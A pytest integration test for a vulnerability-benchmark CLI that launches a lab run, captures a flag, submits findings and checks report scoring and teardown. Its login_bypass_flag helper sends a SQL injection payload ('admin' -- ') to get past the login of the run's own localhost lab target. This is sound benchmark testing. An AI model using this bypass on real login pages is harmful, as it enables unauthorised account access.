"""Slice 2A, end to end against the live stack: `iav bench run --external` launches a suite slice with its patched
control and writes the targets files; a finding.v1 submission is scored with a real captured flag; report
thresholds give the documented exit codes (benchmark.md §7); ending the run removes its instances.

The flag is obtained the way a scanner would: the login bypass against the run's own 127.0.0.1 target. It's kept
in memory and in a temporary findings file deleted right after the submission, and never printed or asserted
in a way pytest would display.

The CLI signs in with this test's own token (IAV_TOKEN_FILE), never with one saved for someone's account. Run it
locally on a throwaway stack and account with tools/ci/integration_local.py test_bench.py."""

from __future__ import annotations

import http.cookiejar
import json
import os
import re
import subprocess
import sys
import urllib.parse
import urllib.request

import pytest

from conftest import REPO, api

FLAG_RE = re.compile(r"IAV\{[0-9a-f]{32}\}")


@pytest.fixture(scope="module")
def cli(token, tmp_path_factory):
    """`iav …` as a subprocess, signed in with the test's token from a file of its own."""
    token_file = tmp_path_factory.mktemp("token") / "token"
    token_file.write_text(token + "\n", encoding="utf-8")
    env = {**os.environ, "IAV_TOKEN_FILE": str(token_file)}

    def run(*args: str, timeout: int = 600) -> subprocess.CompletedProcess:
        return subprocess.run([sys.executable, str(REPO / "tools" / "iav"), *args], capture_output=True, text=True,
                              timeout=timeout, env=env)
    return run


def login_bypass_flag(base: str) -> str | None:
    """acme-shop-sqli's documented flaw (lab-format §10), from the host against the run's target."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=10).read().decode()
    csrf = re.search(r'name="csrf" value="([^"]+)"', page).group(1)
    form = urllib.parse.urlencode({"username": "admin' -- ", "password": "x", "csrf": csrf}).encode()
    opener.open(f"{base}/login", data=form, timeout=10).read()
    m = FLAG_RE.search(opener.open(f"{base}/admin", timeout=10).read().decode())
    return m.group(0) if m else None


def record(port: int, path: str, param: str | None, cwe: list[str], evidence: str, verb: str = "POST") -> dict:
    return {"schema": "finding.v1", "schemaVersion": "1.1", "id": f"it:{port}{path}", "fingerprint": "fp2:" + "e" * 40,
            "title": "integration test finding", "severity": "high", "cves": [], "cwe": cwe,
            "asset": {"id": None, "host": "127.0.0.1", "port": port, "url": f"http://127.0.0.1:{port}{path}",
                      "httpMethod": verb, "parameter": param},
            "method": "remote-check", "confidence": "confirmed",
            "evidence": [{"kind": "http-exchange", "summary": evidence}], "limitations": [], "state": "new",
            "firstSeen": "2026-12-07T00:00:00Z", "lastSeen": "2026-12-07T00:00:00Z",
            "tool": {"name": "kanine", "version": "integration-test"}}


@pytest.fixture()
def run(token, cli, tmp_path):
    out = tmp_path / "targets"
    r = cli("bench", "run", "--suite", "web-core", "--labs", "acme-shop-sqli", "--external", "--with-controls",
            "--timeout", "20", "--out", str(out))
    assert r.returncode == 0, r.stderr
    run_id = re.search(r"run (r_[a-z2-7]{6})", r.stdout).group(1)
    yield run_id, json.loads((out / "targets.json").read_text(encoding="utf-8")), (out / "targets.txt")
    _, view = api("GET", f"/api/runs/{run_id}", token=token)
    if view["status"] in ("starting", "ready"):
        cli("bench", "end", run_id)


def test_external_run_end_to_end(token, cli, run, tmp_path):
    run_id, targets, txt = run
    assert targets["schema"] == "iav.bench-targets.v1" and targets["run"] == run_id and targets["active"] is True
    assert targets["expiresAt"]
    vuln = next(t for t in targets["targets"] if not t["control"])
    control = next(t for t in targets["targets"] if t["control"])
    assert txt.read_text(encoding="utf-8").split() == [t["url"] for t in targets["targets"]]
    # Tooling's C0-12 check: the run shows as active
    status = json.loads(cli("bench", "status", "--json").stdout)
    assert status["active"] is True and run_id in [r["id"] for r in status["runs"]]

    flag = login_bypass_flag(vuln["url"].rstrip("/"))
    got_flag = flag is not None
    assert got_flag, "login bypass found no flag on the run's vulnerable target"
    findings = tmp_path / "findings.jsonl"
    findings.write_text("\n".join(json.dumps(r) for r in (
        record(vuln["port"], "/login", "username", ["CWE-89"], f"admin panel shows {flag}"),
        record(control["port"], "/login", "username", ["CWE-89"], "same payload on the control"),
    )), encoding="utf-8")
    sub = cli("bench", "submit", "--run", run_id, str(findings))
    findings.unlink()
    assert sub.returncode == 0, sub.stderr
    assert "2 accepted, 0 rejected" in sub.stdout

    report_file = tmp_path / "report.json"
    r = cli("bench", "report", run_id, "--out", str(report_file), "--fail-under", "recall=1.0")
    assert r.returncode == 0, r.stderr
    rep_text = report_file.read_text(encoding="utf-8")
    leaked = flag in rep_text or flag in r.stdout or flag in r.stderr or flag in sub.stdout
    assert not leaked, "the flag value appears in the report or CLI output"
    rep = json.loads(rep_text)
    m = rep["metrics"]
    assert (m["tp"], m["fn"], m["fpDecoy"]) == (1, 0, 1)
    assert [(x["lab"], x["flag"]) for x in rep["flagsCaptured"]] == [("acme-shop-sqli", "admin-panel")]
    assert {p["variant"] for p in rep["pins"]} == {"vulnerable", "patched"}
    assert all("@sha256:" in i["ref"] for p in rep["pins"] for i in p["images"]) and rep["pins"][0]["images"]
    # thresholds: the control's decoy hit fails --max-fp-decoy 0 with exit 1
    r = cli("bench", "report", run_id, "--format", "md", "--out", str(tmp_path / "report.md"), "--max-fp-decoy", "0")
    assert r.returncode == 1 and "fpDecoy 1 > 0" in r.stderr
    assert (tmp_path / "report.md").read_text(encoding="utf-8").startswith(f"# IAV benchmark report: run {run_id}")

    r = cli("bench", "end", run_id)
    assert r.returncode == 0, r.stderr
    _, view = api("GET", f"/api/runs/{run_id}", token=token)
    assert view["status"] == "ended" and view["endReason"] == "user"
    status = json.loads(cli("bench", "status", "--json").stdout)
    assert run_id not in [x["id"] for x in status["runs"]]
    for inst in view["instances"]:
        _, iv = api("GET", f"/api/instances/{inst['instance']}", token=token)
        assert iv["status"] in ("stopping", "stopped") and iv["run"] == run_id


def test_bad_run_ids_are_infrastructure_errors(cli):
    assert cli("bench", "report", "r_nope").returncode == 2
    assert cli("bench", "report", "r_zzzzzz").returncode == 2      # well-formed, but no such run (HTTP 404)
